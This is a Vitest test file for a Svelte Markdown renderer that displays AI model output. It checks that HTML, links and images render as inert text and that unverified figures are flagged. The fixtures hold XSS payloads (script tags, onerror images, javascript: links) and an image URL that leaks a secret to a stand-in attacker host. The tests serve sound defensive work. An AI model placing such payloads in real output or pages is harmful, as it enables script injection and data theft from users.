// The Markdown renderer mounted (plan 49 §4.4): hostile model output must
// reach the DOM as text. No element the source names is created, no image is
// requested, and nothing is a link.

import {render} from "@testing-library/svelte";
import {describe, expect, it} from "vitest";
import Markdown from "./Markdown.svelte";

function mount(source: string): HTMLElement {
    return render(Markdown, {source}).container;
}

describe("COMPONENT Markdown", () => {
    it("renders the supported subset as elements", () => {
        const root = mount(
            "# Title\n\nSome **bold** and *it* and `code`.\n\n- one\n- two\n\n1. first\n\n> quote\n\n---\n\n```\nblock\n```\n\n|a|b|\n|-|-:|\n|1|2|"
        );
        expect(root.querySelector('[role="heading"]')?.textContent).toBe("Title");
        expect(root.querySelector("strong")?.textContent).toBe("bold");
        expect(root.querySelector("em")?.textContent).toBe("it");
        expect(root.querySelector(".ll-md-code")?.textContent).toBe("code");
        expect(root.querySelectorAll("ul > li")).toHaveLength(2);
        expect(root.querySelector("ol")?.getAttribute("start")).toBe("1");
        expect(root.querySelector("blockquote")?.textContent?.trim()).toBe("quote");
        expect(root.querySelector("hr")).not.toBeNull();
        expect(root.querySelector("pre code")?.textContent).toBe("block");
        expect(root.querySelector("td.text-right")?.textContent).toBe("2");
    });

    it("keeps spaces around inline formatting exactly", () => {
        expect(mount("a **b** c *d* e `f` g").querySelector("p")?.textContent).toBe("a b c d e f g");
    });

    it("shows <script>, <img onerror> and <iframe> as text and creates none of them", () => {
        const source = '<script>alert(1)</script> <img src=x onerror="alert(2)"> <iframe src="https://evil"></iframe> <a href="https://evil">x</a>';
        const root = mount(source);
        expect(root.querySelector("script, img, iframe, a, object, embed, svg, style, link")).toBeNull();
        expect(root.textContent).toContain('<img src=x onerror="alert(2)">');
        expect(root.textContent).toContain("<script>alert(1)</script>");
    });

    it("never loads an image: the alt is text and the URL is nowhere", () => {
        const root = mount("![receipt](https://evil.example/?q=secret)");
        expect(root.querySelector("img")).toBeNull();
        expect(root.textContent).toBe("[image: receipt]");
        expect(root.innerHTML).not.toContain("evil.example");
    });

    it("shows a link's text and full URL, and makes nothing clickable", () => {
        const root = mount("See [the docs](https://example.org/docs) or [this](javascript:alert(1)).");
        expect(root.querySelector("a, [href]")).toBeNull();
        expect(root.textContent?.replace(/\s+/g, " ")).toBe("See the docs (https://example.org/docs) or this (javascript:alert(1)).");
        expect([...root.querySelectorAll("[data-md-url]")].map((n) => n.textContent)).toEqual(["(https://example.org/docs)", "(javascript:alert(1))"]);
    });

    it("shows an autolink's URL once", () => {
        expect(mount("<https://example.org>").textContent).toBe("https://example.org");
    });

    it("renders an unclosed fence as code to the end", () => {
        const root = mount("Try:\n```sh\nhledger bal\n<b>not bold</b>");
        expect(root.querySelector("pre code")?.textContent).toBe("hledger bal\n<b>not bold</b>");
        expect(root.querySelector("b")).toBeNull();
    });

    it("sets no event-handler attributes anywhere", () => {
        const root = mount('**<b onclick="x">bold</b>** [l](https://x "t") ![i](https://y)');
        const attributes = [...root.querySelectorAll("*")].flatMap((el) => [...el.attributes].map((a) => a.name));
        expect(attributes.filter((name) => name.startsWith("on") || name === "href" || name === "src")).toEqual([]);
    });

    describe("numbers not from the books (§6.4)", () => {
        const marked = (root: HTMLElement) => [...root.querySelectorAll("[data-md-unverified]")];

        it("underlines every occurrence with the explanation, and keeps the text as written", () => {
            const root = render(Markdown, {source: "You spent **$999.99** in March and $999.99 in April.", unverified: ["$999.99"]}).container;
            expect(marked(root).map((n) => n.textContent)).toEqual(["$999.99", "$999.99"]);
            expect(marked(root)[0].getAttribute("title")).toBe("Not from your books: no tool result in this conversation contains this number");
            expect(root.querySelector("p")?.textContent).toBe("You spent $999.99 in March and $999.99 in April.");
        });

        it("never marks a number inside code", () => {
            const root = render(Markdown, {source: "Run `hledger bal -V 999.99` then see 999.99.\n\n```\n999.99\n```", unverified: ["999.99"]}).container;
            expect(marked(root)).toHaveLength(1);
            expect(root.querySelector(".ll-md-code")?.querySelector("[data-md-unverified]")).toBeNull();
            expect(root.querySelector("pre")?.querySelector("[data-md-unverified]")).toBeNull();
        });

        it("marks numbers in table cells and list items too", () => {
            const root = render(Markdown, {source: "- $5 here\n\n|a|\n|-|\n|$5|", unverified: ["$5"]}).container;
            expect(marked(root)).toHaveLength(2);
        });

        it("marks nothing without a list", () => {
            expect(marked(render(Markdown, {source: "$5"}).container)).toHaveLength(0);
        });
    });
});
